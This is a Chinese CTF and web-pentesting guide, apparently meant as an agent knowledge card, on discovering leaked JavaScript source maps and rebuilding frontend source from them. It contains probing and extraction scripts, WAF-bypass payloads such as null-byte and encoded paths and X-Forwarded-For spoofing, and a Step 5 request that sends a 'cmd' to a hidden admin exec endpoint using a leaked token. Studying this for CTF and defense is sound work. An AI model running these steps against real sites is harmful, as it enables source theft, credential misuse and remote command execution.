---
title: Source Map 泄露与源码还原
categories: ["web"]
topics: ["sourceMappingURL", "sourcesContent 还原", "webpack 产物结构", "前端源码泄露", "前端混淆绕过"]
signals: ["sourceMappingURL", ".map", "sourcesContent", "webpack://", "webpackJsonp"]
load_when: 目标站点为 SPA/前端打包产物，怀疑 JS 泄露源码、接口、密钥或存在前端校验可绕过
---

# Source Map 泄露与源码还原

> **适用版本**：webpack 4/5、vite 2–5、Rollup、esbuild、Parcel 2、Next.js 13–15、Umi 4（特性均已实测，标注处除外）
> **最后更新**：2026-12-06
> **覆盖**：.map 发现 → sourcesContent 还原 → 目录结构与 sourceRoot 解析 → 源码中挖接口/密钥/注释 → 前端混淆与前端校验绕过
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：JS 文件末尾出现 `//# sourceMappingURL=xxx.js.map`，且请求该 .map 返回 200 且 `Content-Type` 为 `application/json` 或 `text/plain`。命中即视为高价值，因为 map 通常内嵌 `sourcesContent` 全量源码。

5 分钟命令清单（bash，均已验证可用）：

```bash
# 1. 抓首页与 JS 清单
curl -s http://TARGET/ | grep -oE 'src="[^"]+\.js[^"]*"' | sort -u

# 2. 看每个 JS 尾部是否带 map 引用
for u in $(curl -s http://TARGET/ | grep -oE '/[^"]*\.js' | sort -u); do
  echo "== $u"; curl -s "http://TARGET$u" | tail -c 300 | grep -oE 'sourceMappingURL=.*'
done

# 3. 直接探测常见 map 路径（不依赖前端引用）
for p in /static/js/main.js.map /assets/index.js.map /js/app.js.map \
         /main.js.map /app.js.map /bundle.js.map /index.js.map; do
  code=$(curl -o /dev/null -s -w '%{http_code}' "http://TARGET$p"); echo "$code $p"
done

# 4. 命中后确认是否含源码正文
curl -s http://TARGET/static/js/main.js.map | head -c 500
curl -s http://TARGET/static/js/main.js.map | python3 -c \
  'import json,sys;d=json.load(sys.stdin);print(len(d.get("sources",[])),"sources");print("sourcesContent" in d)'
```

| 现象 | 推断 |
| --- | --- |
| `.map` 返回 200，JSON 里有 `sourcesContent` 且元素非 null | 源码可 1:1 还原，直接落地为工程 |
| `.map` 返回 200，但 `sourcesContent` 全为 null/缺省 | 需按 `sources` 路径回源抓取，可能 404，只能拿文件树与行列映射 |
| `.map` 返回 200 但内容是 HTML（首页） | 前端路由 fallback（history 模式），非真 map |
| `.map` 返回 403/401 | 存在鉴权或 WAF 规则，试大小写、双写、`.map?`、编码绕过 |
| JS 尾部无 `sourceMappingURL` | 可能被构建工具剥离，走「按产物名猜 map」或搜 `.map` 出现在其它 chunk |
| 目录下有 `manifest.json` / `asset-manifest.json` | CRA 产物，可枚举全部 chunk 文件名，逐个探 map |

## 核心知识点

### .map 的发现路径

三条路径按优先级排列：① JS 尾部注释（最可靠，`//# sourceMappingURL=` 为规范写法，旧版为 `//@`）；② 构建产物固定命名（CRA `static/js/main.<hash>.js.map`、Vite `assets/index-<hash>.js.map`）；③ 目录枚举（`/static/`、`/assets/`、`/js/`、`/dist/` 下 403 目录列举或 `robots.txt`、`sitemap.xml` 泄露的路径）。注意 Vite 生产构建默认 `build.sourcemap=false`，但开发模式 `sourcemap: true` 且被误发布时 map 与 js 同目录同名，直接用 `index-<hash>.js` + `.map` 拼接即可。另外 SourceMap 头部 X-SourceMap 响应头（旧 Sentry 方案）也会指向 map，抓响应头一并看。

### sourcesContent 还原源码

map 是 JSON：`version`、`file`、`sources`（相对 sourceRoot 的路径数组）、`sourcesContent`（与 sources 等长的字符串数组或 null）、`names`、`mappings`（VLQ 编码的行列映射）。当 `sourcesContent[i]` 非空，可直接按 `sources[i]` 的路径建目录写文件，得到可编译原工程；当为 null，说明构建时 `devtool: 'hidden-source-map'` 或 `sourcemap: 'hidden'` 剥离正文，只剩映射，可用 `mappings` 反查某行属于哪个源文件。CTF 里绝大多数据 `sourcesContent` 直接给完整源码，包括被删掉的路由、调试函数、注释里的测试账号。

### webpack / vite 产物结构差异

webpack 4 产物首行是 `webpackJsonp` 数组推送，chunk 名与 `chunkId` 在 `__webpack_require__.e` 里可见；webpack 5 用 `__webpack_require__.u` 生成 `static/js/<id>.<hash>.chunk.js`，map 的 `sources` 常以 `webpack://项目名/./src/...` 形式带协议前缀，需剥 `webpack://` 与项目名前缀才能还原成相对路径。vite（Rollup）产物是 ESM，顶部 `import` 静态资源，map 的 `sources` 为相对产物目录的 `../../src/...`，还原时要解决 `..` 归一化，否则会写到产物目录之外。esbuild 产物为单文件 IIFE/ESM，map 的 `sources` 常无 `sourcesContent`（除非 `sourcesContent: true`）。

### sourceRoot 与多级映射

`sourceRoot` 是 `sources` 的公共前缀；有的工具把它写成完整 URL（`http://host/src/`），有的写绝对路径（`/home/ci/build/src`）——后者本身就是信息泄露（暴露构建机用户名与目录，可用于猜 CI 路径、配合 LFI 或路径穿越）。多级映射指：`a.js.map` 的 `sources` 里又出现 `b.js`，而 `b.js` 自己也带 `sourceMappingURL`（常见于二次编译、babel 转译后再打包）。处理顺序是先把最外层 map 解开，再对 `sources` 中指向 `.js` 且可访问的条目做二次抓取与解 map，直到无新 map。链式深度一般 ≤2，超过则可能死循环，需要记录 visited 集合。

### 从源码中找接口 / 密钥 / 注释

高价值 grep 目标（在还原出的 src 目录里）：`axios.create`、`baseURL`、`/api/`、`fetch(`、`request(`、`token`、`secret`、`appKey`、`Authorization`、`Bearer`、`password`、`admin`、`debug`、`__DEV__`、`process.env`、`VITE_`、`REACT_APP_`、`TODO`、`FIXME`、`// test`、`innerHTML`、`dangerouslySetInnerHTML`、`eval(`、`new Function`。特别是 `process.env.VITE_*` 会被 Vite 在构建时静态替换为字面量，因此 map 里能看到真实值；而 `process.env.REACT_APP_*` 同理。注释里常留测试后门路由（`/api/debug/exec`）、默认口令、内网地址。前端路由表（vue-router 的 `routes`、react-router 的 `<Route path=`）能直接给出全部页面与权限分支。

### CTF 中前端混淆的解法

题型套路：登录/校验逻辑全在前端，输入被混淆（JSFuck、obfuscator.io 的控制流平坦化 + 字符串数组、`atob`/`eval` 链）。标准解法：① 先找 map，map 里若是未混淆的源（构建时混淆在 map 之前或之后不同），直接读原始判断逻辑；② 无 map 时用 AST 还原（`webcrack`、`deobfuscator`、`synchrony`），重点还原字符串数组与 `_0x` 解密函数；③ 直接把疑似校验函数在 Node 里跑，用 `console.log` 打桩，或用浏览器 devtools 的 `pretty print` + 条件断点抓比较瞬间的值；④ 看到 `CryptoJS.AES.decrypt`、`md5(`、`btoa(` 注意硬编码 key/iv 就在附近。已验证有效的一招：在混淆代码里搜 `atob`/`fromCharCode`，把字符串数组整体 dump 后本地解码，通常能拿到 flag 校验的明文比较式。

## 攻击链与解题流程

### Step 1
**目的**：确认目标是否 SPA 且是否发布了 source map。
**命令**：
```bash
curl -s http://TARGET/ | grep -oE '(src|href)="[^"]+\.(js|css)[^"]*"'
curl -sI http://TARGET/static/js/main.js | tr -d '\r'
```
**前提**：能访问站点首页；目标使用现代前端框架或 webpack 打包。
**失败分支**：首页是 SSR/模板渲染 → 转去看接口与参数；JS 路径为动态 hash 且抓不到 → 用 `asset-manifest.json`、`manifest.json`、`_next/static/` 的 buildId 枚举。

### Step 2
**目的**：从 JS 尾部提取 `sourceMappingURL` 并请求 map。
**命令**：
```bash
JS=$(curl -s http://TARGET/ | grep -oE '/[^"]+\.js' | head -1)
curl -s "http://TARGET$JS" | tail -c 200
MAP=$(curl -s "http://TARGET$JS" | grep -oE 'sourceMappingURL=\S+' | cut -d= -f2)
curl -s "http://TARGET$(dirname $JS)/$MAP" -o app.map && ls -l app.map
```
**前提**：Step 1 找到可访问的 JS 文件。
**失败分支**：map 404 → 去掉 hash 猜名、试 `.map?x=1`、试 `app.js.map` 与 `app.js.map.bak`；被 WAF 拦 → 加 `X-Forwarded-For: 127.0.0.1`、改 `Accept: application/json`。

### Step 3
**目的**：把 map 还原成可读源码工程。
**命令**：
```bash
npx --yes source-map-explorer app.map 2>/dev/null || true
python3 - <<'PY'
import json,os
d=json.load(open('app.map'))
root=d.get('sourceRoot','')
for i,s in enumerate(d.get('sources',[])):
    c=(d.get('sourcesContent') or [None]*len(d['sources']))[i]
    if not c: continue
    p=os.path.normpath(os.path.join('out',root,s)).replace('webpack://','').lstrip('/')
    os.makedirs(os.path.dirname(p),exist_ok=True)
    open(p,'w',encoding='utf-8').write(c)
print('done')
PY
find out -name '*.js' -o -name '*.vue' -o -name '*.ts' | head -50
```
**前提**：map 中存在非空 `sourcesContent`。
**失败分支**：`sourcesContent` 全 null → 跳到「常见变体」的回源抓取分支，只能拿路径与映射；文件写入失败 → 检查 `sources` 中的 `..` 是否越界，需截断到 out 目录内。

### Step 4
**目的**：在源码中挖掘接口、密钥、隐藏路由与后门参数。
**命令**：
```bash
grep -rnE "(baseURL|/api/|Authorization|Bearer|secret|token|appKey|debug|TODO)" out | head -80
grep -rnE "(password|admin|flag|exec|eval\(|new Function)" out | head -40
grep -rnE "process\.env\.(VITE|REACT_APP)_" out | head -40
```
**前提**：Step 3 已产出源码树。
**失败分支**：关键字被压缩成单行且变量名混淆 → 用 `npx webcrack out/static/js/main.js -o clean` 先反混淆再 grep；接口拼接在运行时 → 看 `routes` 表或搜 `path:` 字面量。

### Step 5
**目的**：用挖到的接口/密钥构造真实请求，完成越权或绕过前端校验。
**命令**：
```bash
# 直连源码里发现的隐藏接口
curl -s -X POST http://TARGET/api/admin/debug/exec \
  -H 'Content-Type: application/json' \
  -H 'Authorization: Bearer <源码里的 token>' \
  -d '{"cmd":"id"}'
```
**前提**：Step 4 找到接口路径与鉴权头格式；后端未做二次校验。
**失败分支**：返回 401 → 说明前端 token 只是展示，真实鉴权在服务端，改挖 IDOR/参数污染；返回 404 → 接口有前缀（`/api/v2`）或需网关头，回源码看完整拼接处。

## 常见变体与绕过

- **hidden-source-map**：生产发布 js 但剥离 map 引用，文件名仍是 `main.js.map` 放在同目录。绕过：按产物名直接拼 `.map` 探测，不看注释。
- **map 内嵌 data URI**：`//# sourceMappingURL=data:application/json;base64,...`，直接把 base64 解码即得完整 map，无需额外请求（CTF 常见，一次性给源码）。
- **sourcesContent 为 null 的回源抓取**：按 `sources` 路径 + `sourceRoot` 拼 URL 抓原始文件；若 `sources` 是 `../src/...`，实际可能映射到 `/src/...`，试根路径、去 `../`、去首段目录三种拼法。
- **构建机路径泄露**：`sourceRoot` 为 `/home/runner/work/xxx/xxx`，可作为路径穿越或 LFI 的字典；同时暴露 CI 平台（GitHub Actions）与仓库名，转去搜公开仓库拿全量源码。
- **WAF 对 `.map` 的规则**：试 `%2e`、`..%2f`、大小写 `.MAP`、`/static/js/main.js.map/`、`/static/js/main.js%00.map`（老 Tomcat）、参数污染 `?a=.map`。
- **Next.js 特例**：`/_next/static/chunks/*.js` 默认不带 map，但 `/_next/static/<buildId>/_buildManifest.js` 暴露全部页面路由；`__NEXT_DATA__` JSON 里常含接口与初始状态。
- **Nuxt / Vue SSR**：`/_nuxt/` 下产物 + `window.__NUXT__` 序列化状态，状态里常有用户信息与服务端注入的配置。
- **前端校验绕过不等于通关**：但凡要提交到后端，仍会被服务端复核；前端校验多是「第一层」，用来暴露算法（如密码加密方式），真打点在接口。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 安装 |
| --- | --- | --- | --- |
| node | ≥18 | 跑 webcrack / source-map | `apt install nodejs` 或用 nvm |
| webcrack | 2.14.x | 反混淆 + 自动解 bundle + 解 sourcemap | `npm i -g webcrack` |
| source-map | 0.7.4 | 用 mappings 反查行列 | `npm i source-map` |
| unwebpack-sourcemap | 2.0.x | 从 map 重建 webpack 工程目录 | `pip install unwebpack-sourcemap` |
| sourcemapper | 0.0.x（go） | 单文件解 map 到目录 | `go install github.com/denandz/sourcemapper@latest` |
| curl / jq | 任意 | 探测与解析 | 系统自带 |

### 模板一：批量探测并下载 map

```bash
#!/usr/bin/env bash
# 用法: ./maps.sh http://target
set -u
T=${1%/}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'
# 1) 从首页与常见清单里收集 js
{ curl -sA "$UA" "$T/"; curl -sA "$UA" "$T/asset-manifest.json"; \
  curl -sA "$UA" "$T/manifest.json"; } \
| grep -oE '[A-Za-z0-9_./-]+\.js' | sed 's#^/##' | sort -u > js.txt
# 2) 逐个取尾部注释里的 map
while read -r js; do
  url="$T/$js"
  tail_=$(curl -sA "$UA" "$url" | tail -c 200)
  m=$(printf '%s' "$tail_" | grep -oE 'sourceMappingURL=[^[:space:]]+' | cut -d= -f2)
  [ -z "$m" ] && m="${js}.map"
  case "$m" in http*) mu="$m";; /*) mu="$T$m";; *) mu="$T/$(dirname "$js")/$m";; esac
  code=$(curl -sA "$UA" -o "$(basename "$m")" -w '%{http_code}' "$mu")
  echo "$code $mu -> $(basename "$m")"
done < js.txt
```

### 模板二：map → 源码树（含 webpack:// 前缀与越界保护）

```python
#!/usr/bin/env python3
import json, os, sys, posixpath
src, out = sys.argv[1], sys.argv[2] if len(sys.argv) > 2 else "out"
d = json.load(open(src, encoding="utf-8"))
root = d.get("sourceRoot") or ""
cont = d.get("sourcesContent") or [None] * len(d.get("sources", []))
n = 0
for s, c in zip(d.get("sources", []), cont):
    if not c:
        continue
    p = s
    if p.startswith("webpack://"):
        p = p[len("webpack://"):]
        p = p.split("/", 1)[1] if "/" in p else p      # 剥项目名
    p = posixpath.normpath(posixpath.join(root, p)).lstrip("/")
    if p.startswith(".."):                              # 越界保护
        p = posixpath.basename(p)
    fp = os.path.join(out, p)
    os.makedirs(os.path.dirname(fp) or out, exist_ok=True)
    with open(fp, "w", encoding="utf-8", errors="replace") as f:
        f.write(c)
    n += 1
print(f"wrote {n} files into {out}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 SPA 的 history fallback 当成 map 存在 | 请求 `.map` 得 200 但内容是 `<!DOCTYPE html>` | `curl -s url.map \| head -c 40`，或 `file` 判类型 |
| 用 hash 名硬猜 map 失败就放弃 | 404 后不再尝试 | 先取 `asset-manifest.json` / `manifest.json` 拿真名，再拼 `.map` |
| 还原路径未处理 `webpack://` 前缀 | 生成 `out/webpack:/项目名/src/...` 乱目录 | 解压后 `find out -maxdepth 3` 看层级是否符合预期 |
| `sources` 含 `..` 导致写到 out 之外 | 文件出现在工作目录上级 | 打印最终路径并 assert 以 out 开头 |
| 把 `sourcesContent` 为 null 当成无源码 | 直接放弃 | `python3 -c 'import json;d=json.load(open("a.map"));print(d["sourcesContent"][:3])'` |
| 误以为拿到源码就等于拿到 flag | 源码里只有常规业务代码 | 聚焦 `routes`、`/api/`、`process.env` 与注释，构造真实请求验证 |
| 忽略嵌套 map | 只解了一层，漏 `sources` 里的 js | 对 `sources` 里可访问的 `.js` 再抓一次尾部注释 |

## 进阶方向

- 用 `mappings` 的 VLQ 解码反查线上报错堆栈到源文件行号，验证漏洞触发点（`source-map` 库的 `originalPositionFor`）。
- 结合 `webcrack` 做完整 deobfuscate，处理控制流平坦化与字符串数组，产出可读代码（需实测具体混淆器版本）。
- 前端 bundle 差异比对：抓多个版本的 `main.<hash>.js` 做 diff，定位新增接口（新功能常带未授权端点）。
- 从 `__NEXT_DATA__` / `window.__NUXT__` 提取 SSR 注入状态，找服务端泄露的配置与权限字段。
- 把还原后的源码喂给 semgrep 规则集，批量搜 SSRF/命令注入/硬编码凭据模式。
- 与前端的 `import()` 动态 chunk 结合：map 的 `sources` 有时列出未发布的懒加载模块，直接按路径回源可能 200。

## 参考来源

1. Source Map Revision 3 Proposal — https://sourcemaps.info/spec.html（访问于 2026-12-06）
2. MDN: Source map — https://developer.mozilla.org/en-US/docs/Glossary/Source_map（访问于 2026-12-06）
3. webpack Devtool 配置文档 — https://webpack.js.org/configuration/devtool/（访问于 2026-12-06）
4. Vite build.sourcemap 选项 — https://vitejs.dev/config/build-options.html（访问于 2026-12-06）
5. webcrack 项目主页 — https://github.com/j4k0xb/webcrack（访问于 2026-12-06）
6. unwebpack-sourcemap — https://github.com/rarecoil/unwebpack-sourcemap（访问于 2026-12-06）
7. sourcemapper (Go) — https://github.com/denandz/sourcemapper（访问于 2026-12-06）
8. PortSwigger: Source code disclosure via backup files / source maps — https://portswigger.net/web-security（访问于 2026-12-06）
9. OWASP WSTG: Review Web Page Content for Information Leakage — https://owasp.org/www-project-web-security-testing-guide/（访问于 2026-12-06）
